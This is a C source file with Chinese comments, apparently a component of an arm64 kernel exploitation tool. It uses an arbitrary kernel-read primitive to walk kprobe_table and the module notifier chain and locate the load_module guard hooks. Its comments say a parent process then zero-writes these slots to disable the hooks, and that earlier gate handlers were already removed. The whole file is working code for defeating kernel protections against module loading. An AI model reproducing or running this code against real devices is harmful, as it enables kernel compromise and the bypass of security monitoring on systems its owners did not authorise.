#define _GNU_SOURCE 1
#include <inttypes.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#include "kprobe.h"
#include "load_module_guard.h"

/*
 * 纯 kread 实现，不调用任何会拿内核锁的接口（unregister_kprobe /
 * blocking_notifier_chain_unregister），也不改断点指令。
 *
 * 结构体布局（arm64，4.x~6.x 一致）：
 *   - struct kprobe: hlist@0x00, list@0x10, nmissed@0x20, addr@0x28,
 *     symbol_name@0x30, offset@0x38, pre_handler@0x40
 *     （Shark-Moto 用 entry+0x30、entry=&kp->list 表达同一个位置）。
 *     addr/list/pre 三个偏移由调用方从 profile 传入，见 struct lmg_offsets；
 *   - struct blocking_notifier_head: struct rw_semaphore rwsem; head;
 *     head 的偏移随 rw_semaphore 是否带 DEBUG_LOCK_ALLOC / DEBUG_RWSEMS 变
 *     （0x38/0x40/0x48），profile 给 BTF 值，运行时再用候选兜底；
 *   - struct notifier_block: notifier_call@0x00, next@0x08, priority@0x10
 *     （notifier_call 是首成员，任何版本都不变；next 偏移可由 profile 覆盖）。
 */

#define KPROBE_HASH_BITS	6
#define KPROBE_TABLE_SIZE	(1u << KPROBE_HASH_BITS)
#define GOLDEN_RATIO_64		0x61C8864680B583EBULL

/* arm64 内核地址下限（39/48/52 位 VA 都在此之上），挡明显不是指针的值 */
#define KERNEL_PTR_MIN		0xffff000000000000ULL

#define MAX_HLIST_NODES		64
#define MAX_AGGR_ENTRIES	16
#define MAX_NOTIFIER_NODES	32

/* kread_batch 单次最多 32 个地址（kprobe.h），批量扫表按这个上限分批 */
#define KREAD_MAX_ADDRS		32

/* notifier_block.notifier_call 是首成员，所有版本都在 0 */
#define NB_CALL_OFF		0u

static void add_slot(struct lmg_result *r, uint64_t slot)
{
	if (!slot)
		return;
	for (int i = 0; i < r->n; i++)
		if (r->slots[i] == slot)
			return;
	if (r->n < LMG_MAX_SLOTS)
		r->slots[r->n++] = slot;
}

static void add_notify_slot(struct lmg_result *r, uint64_t slot, uint64_t next)
{
	if (!slot)
		return;
	for (int i = 0; i < r->n_notify; i++)
		if (r->notify_slots[i] == slot)
			return;
	if (r->n_notify < LMG_MAX_NOTIFY) {
		r->notify_slots[r->n_notify] = slot;
		r->notify_next_vals[r->n_notify] = next;
		r->n_notify++;
	}
}

static int rd64(uint64_t addr, uint64_t *out)
{
	return kread_batch(&addr, 1, out);
}

static int rd64s(const uint64_t *addr, int n, uint64_t *out)
{
	if (kread_batch(addr, n, out))
		return -1;
	return 0;
}

/*
 * 桶号兜底：算出的桶里没命中时，把整个 kprobe_table 扫一遍。
 * Shark-Moto 是逐地址 rd_u64（64 桶 × 8 节点，最多几百次 tracefs 往返），
 * 这里用 kread_batch 的批量能力压到 4 次：两次读桶头，两次读非空桶头的
 * kprobe->addr。只读，不写，未命中就直接丢弃。
 *
 * 只兜"桶号算错"（厂商改了 KPROBE_HASH_BITS 或表布局）。命中条件仍是
 * kp->addr == lm，地址本身错了它救不了。每桶只看头节点：目标在该桶里
 * 排在第二位（撞库）时这里覆盖不到，接受这个盲区。
 */
static uint64_t scan_all_buckets(uint64_t lm, uint64_t kt, uint32_t addr_off)
{
	uint64_t head[KPROBE_TABLE_SIZE] = { 0 };
	uint64_t q[KREAD_MAX_ADDRS], v[KREAD_MAX_ADDRS];
	int idx[KREAD_MAX_ADDRS];
	int b, i, m;

	for (b = 0; b < (int)KPROBE_TABLE_SIZE; b += KREAD_MAX_ADDRS) {
		int n = (int)KPROBE_TABLE_SIZE - b;

		if (n > KREAD_MAX_ADDRS)
			n = KREAD_MAX_ADDRS;
		for (i = 0; i < n; i++)
			q[i] = kt + (uint64_t)(b + i) * 8;
		if (rd64s(q, n, head + b))
			return 0;
	}

	for (b = 0; b < (int)KPROBE_TABLE_SIZE; b += KREAD_MAX_ADDRS) {
		m = 0;
		for (i = b; i < b + KREAD_MAX_ADDRS &&
			    i < (int)KPROBE_TABLE_SIZE; i++) {
			if (head[i] < KERNEL_PTR_MIN)
				continue;
			q[m] = head[i] + addr_off;
			idx[m] = i;
			m++;
		}
		if (!m)
			continue;
		if (rd64s(q, m, v))
			continue;	/* 单批读失败不放弃整轮扫描 */
		for (i = 0; i < m; i++)
			if (v[i] == lm)
				return head[idx[i]];
	}
	return 0;
}

/*
 * 从 node 开始走桶内 hlist，命中 addr == lm 后把该探针自己和同一地址
 * 聚合链上的 pre_handler 收进 out->slots。返回 0 正常 / -1 读失败。
 * *walked 回报实际走了几个节点，*matched 回报是否遇到 addr == lm 的节点
 * —— 已拆过的门禁 pre_handler 是 0，slots 为空但 matched 仍为 1，
 * 调用方据此区分"本来就没挂"和"挂过但已经清了"。
 */
static int collect_match(struct lmg_result *out, uint64_t node, uint64_t lm,
			 struct lmg_offsets off, int *walked, int *matched)
{
	uint32_t list_pre_off = off.pre_off - off.list_off;
	uint64_t next, kaddr, head, entry, pre;
	int i;

	if (matched)
		*matched = 0;
	for (i = 0; i < MAX_HLIST_NODES && node; i++) {
		uint64_t q[2], v[2];

		if (node < KERNEL_PTR_MIN) {
			dprintf(STDOUT_FILENO, "[hook] bad node %#" PRIx64 "\n", node);
			break;
		}
		q[0] = node;			/* hlist_node.next */
		q[1] = node + off.addr_off;	/* kprobe->addr */
		if (rd64s(q, 2, v))
			return -1;
		next = v[0];
		kaddr = v[1];
		if (kaddr != lm) {
			node = next;
			continue;
		}
		if (matched)
			*matched = 1;

		/* 聚合体自身。单探针时 list 自环，下面会提前 break。 */
		if (rd64(node + off.pre_off, &pre))
			return -1;
		if (pre >= KERNEL_PTR_MIN)
			add_slot(out, node + off.pre_off);

		/* kprobe->list：同一地址的其它探针 */
		head = node + off.list_off;
		if (rd64(head, &entry))
			return -1;
		for (int k = 0; k < MAX_AGGR_ENTRIES && entry; k++) {
			if (entry == head)
				break;	/* 单探针：list 指向自己 */
			if (entry < KERNEL_PTR_MIN) {
				dprintf(STDOUT_FILENO,
					"[hook] bad list entry %#" PRIx64 "\n", entry);
				break;
			}
			if (rd64(entry + list_pre_off, &pre))
				return -1;
			if (pre >= KERNEL_PTR_MIN)
				add_slot(out, entry + list_pre_off);
			if (rd64(entry, &entry))
				return -1;
		}
		break;	/* 同一地址的探针都在这个聚合体里 */
	}
	if (walked)
		*walked = i;
	return 0;
}

/*
 * 在 kprobe_table 里找 addr == lm 的探针，把它自己以及同地址聚合链上的
 * pre_handler 槽位收进 out->slots。返回 LMG_OK / LMG_E_READ / LMG_E_NONE。
 */
static int find_kprobes(struct lmg_result *out, uint64_t lm, uint64_t kt,
			struct lmg_offsets off)
{
	uint64_t bucket, node = 0, hit;
	int walked = 0, matched = 0;

	/* profile 给的偏移先过一遍：pre_off <= list_off 时下面的无符号差值
	 * 会回绕，回绕出的地址若被当成槽位，父进程就会零写到无关内核内存。
	 * 这时整段跳过，当成 profile 有问题处理。 */
	if (!off.addr_off || off.pre_off <= off.list_off ||
	    off.pre_off - off.list_off > 0x100) {
		dprintf(STDOUT_FILENO,
			"[hook] bad kprobe offsets addr=%u list=%u pre=%u\n",
			off.addr_off, off.list_off, off.pre_off);
		return LMG_E_SYMS;
	}

	/* kprobe_table 是 hlist_head 数组，桶号取 hash_64(addr, 6) 的高 6 位 */
	bucket = ((lm * GOLDEN_RATIO_64) >> (64 - KPROBE_HASH_BITS)) &
		 (KPROBE_TABLE_SIZE - 1);
	if (rd64(kt + bucket * 8, &node)) {
		dprintf(STDOUT_FILENO,
			"[hook] kread kprobe_table failed bucket=%" PRIu64 "\n", bucket);
		return LMG_E_READ;
	}
	dprintf(STDOUT_FILENO,
		"[hook] load_module=%#" PRIx64 " kprobe_table=%#" PRIx64
		" bucket=%" PRIu64 " head=%#" PRIx64 "\n",
		lm, kt, bucket, node);

	if (node && collect_match(out, node, lm, off, &walked, &matched))
		return LMG_E_READ;
	if (matched)
		return LMG_OK;		/* 探针在，只是没有活着的 pre_handler */

	hit = scan_all_buckets(lm, kt, off.addr_off);
	if (!hit) {
		dprintf(STDOUT_FILENO,
			"[hook] no kprobe attached to load_module"
			" (bucket=%" PRIu64 " walked=%d, table scan miss)\n",
			bucket, walked);
		return LMG_E_NONE;
	}
	dprintf(STDOUT_FILENO,
		"[hook] bucket %" PRIu64 " miss (walked=%d),"
		" table scan hit %#" PRIx64 "\n", bucket, walked, hit);
	if (collect_match(out, hit, lm, off, &walked, &matched))
		return LMG_E_READ;
	if (!matched) {
		dprintf(STDOUT_FILENO,
			"[hook] table scan node %#" PRIx64 " no longer matches\n", hit);
		return LMG_E_NONE;
	}
	return LMG_OK;
}

/*
 * 从 head_addr 沿 notifier_block.next 走，找到 notifier_call == tmn 的节点，
 * 把 &node->next 和当前 next 值记下来。返回 LMG_OK / LMG_E_READ / LMG_E_NONE。
 */
static int walk_notifier_chain(struct lmg_result *out, uint64_t head_addr,
			       uint64_t tmn, uint32_t next_off)
{
	uint64_t nb = 0;

	if (rd64(head_addr, &nb))
		return LMG_E_READ;

	for (int steps = 0; steps < MAX_NOTIFIER_NODES && nb; steps++) {
		uint64_t q[2], v[2];

		if (nb < KERNEL_PTR_MIN) {
			dprintf(STDOUT_FILENO,
				"[hook] bad notifier node %#" PRIx64 "\n", nb);
			return LMG_E_NONE;
		}
		q[0] = nb + NB_CALL_OFF;	/* notifier_block.notifier_call */
		q[1] = nb + next_off;		/* notifier_block.next */
		if (rd64s(q, 2, v))
			return LMG_E_READ;
		if (v[0] == tmn) {
			add_notify_slot(out, nb + next_off, v[1]);
			return LMG_OK;
		}
		nb = v[1];
	}
	return LMG_E_NONE;
}

/*
 * head 偏移优先用 profile 里的 BTF 值，失败再试 rw_semaphore 布局的常见
 * 候选。只有链上真的出现 trace_module_notify 才算命中，所以试错是安全的：
 * 偏移不对只会读到无关数据然后继续下一个候选。
 */
static int find_notify(struct lmg_result *out, uint64_t mnl, uint64_t tmn,
		       uint32_t head_off, uint32_t next_off)
{
	static const uint32_t cand[] = { 0x40u, 0x38u, 0x48u };
	uint32_t tried[4];
	int ntried = 0;
	int saw_read = 0;
	int rc = LMG_E_NONE;

	for (int i = -1; i < (int)(sizeof(cand) / sizeof(cand[0])); i++) {
		uint32_t off = (i < 0) ? head_off : cand[i];
		int dup = 0;

		if (!off)
			continue;
		for (int k = 0; k < ntried; k++)
			if (tried[k] == off)
				dup = 1;
		if (dup)
			continue;
		tried[ntried++] = off;

		/* 打一行候选值，偏移不对时能直接看出读到了什么 */
		{
			uint64_t head = 0;

			if (!rd64(mnl + off, &head))
				dprintf(STDOUT_FILENO,
					"[hook] notify cand head_off=%#" PRIx32
					" head=%#" PRIx64 "\n", off, head);
		}

		rc = walk_notifier_chain(out, mnl + off, tmn, next_off);
		if (rc == LMG_OK) {
			dprintf(STDOUT_FILENO,
				"[hook] notifier_list=%#" PRIx64
				" head_off=%#" PRIx32 " next_slot=%#" PRIx64
				" next=%#" PRIx64 "\n",
				mnl, off,
				out->notify_slots[out->n_notify - 1],
				out->notify_next_vals[out->n_notify - 1]);
			return LMG_OK;
		}
		if (rc == LMG_E_READ)
			saw_read = 1;
	}
	return saw_read ? LMG_E_READ : LMG_E_NONE;
}

int lmg_find(struct lmg_result *out, struct lmg_targets t, struct lmg_layout l)
{
	int have_kprobe, have_notify;
	int krc = LMG_E_NONE, nrc = LMG_E_NONE;

	if (!out)
		return -1;
	memset(out, 0, sizeof(*out));
	out->load_module = t.load_module;
	out->kprobe_table = t.kprobe_table;

	have_kprobe = t.load_module && t.kprobe_table;
	have_notify = t.module_notify_list && t.trace_module_notify;
	if (!have_kprobe && !have_notify) {
		/* 地址由调用方保证，走到这里就是 profile 没给（值 0） */
		dprintf(STDOUT_FILENO,
			"[hook] invalid address: load_module=%#" PRIx64
			" kprobe_table=%#" PRIx64 " notify_list=%#" PRIx64
			" trace_notify=%#" PRIx64 "\n",
			t.load_module, t.kprobe_table,
			t.module_notify_list, t.trace_module_notify);
		out->err = LMG_E_SYMS;
		return -1;
	}

	if (have_kprobe) {
		krc = find_kprobes(out, t.load_module, t.kprobe_table, l.kprobe);
	} else {
		dprintf(STDOUT_FILENO,
			"[hook] kprobe targets missing, skip kprobe stage\n");
	}

	if (have_notify) {
		nrc = find_notify(out, t.module_notify_list, t.trace_module_notify,
				  l.notify_head_off, l.notifier_next_off);
	} else {
		dprintf(STDOUT_FILENO,
			"[hook] notifier targets missing, skip notify stage\n");
	}

	if (out->n || out->n_notify) {
		out->err = LMG_OK;
		return 0;
	}
	/* 两边都空：偏移/符号问题优先暴露，其次读失败，最后才是"没找到"
	 * （地址全缺已在上面返回）。 */
	if (krc == LMG_E_SYMS || nrc == LMG_E_SYMS)
		out->err = LMG_E_SYMS;
	else if (krc == LMG_E_READ || nrc == LMG_E_READ)
		out->err = LMG_E_READ;
	else
		out->err = LMG_E_NONE;
	return -1;
}
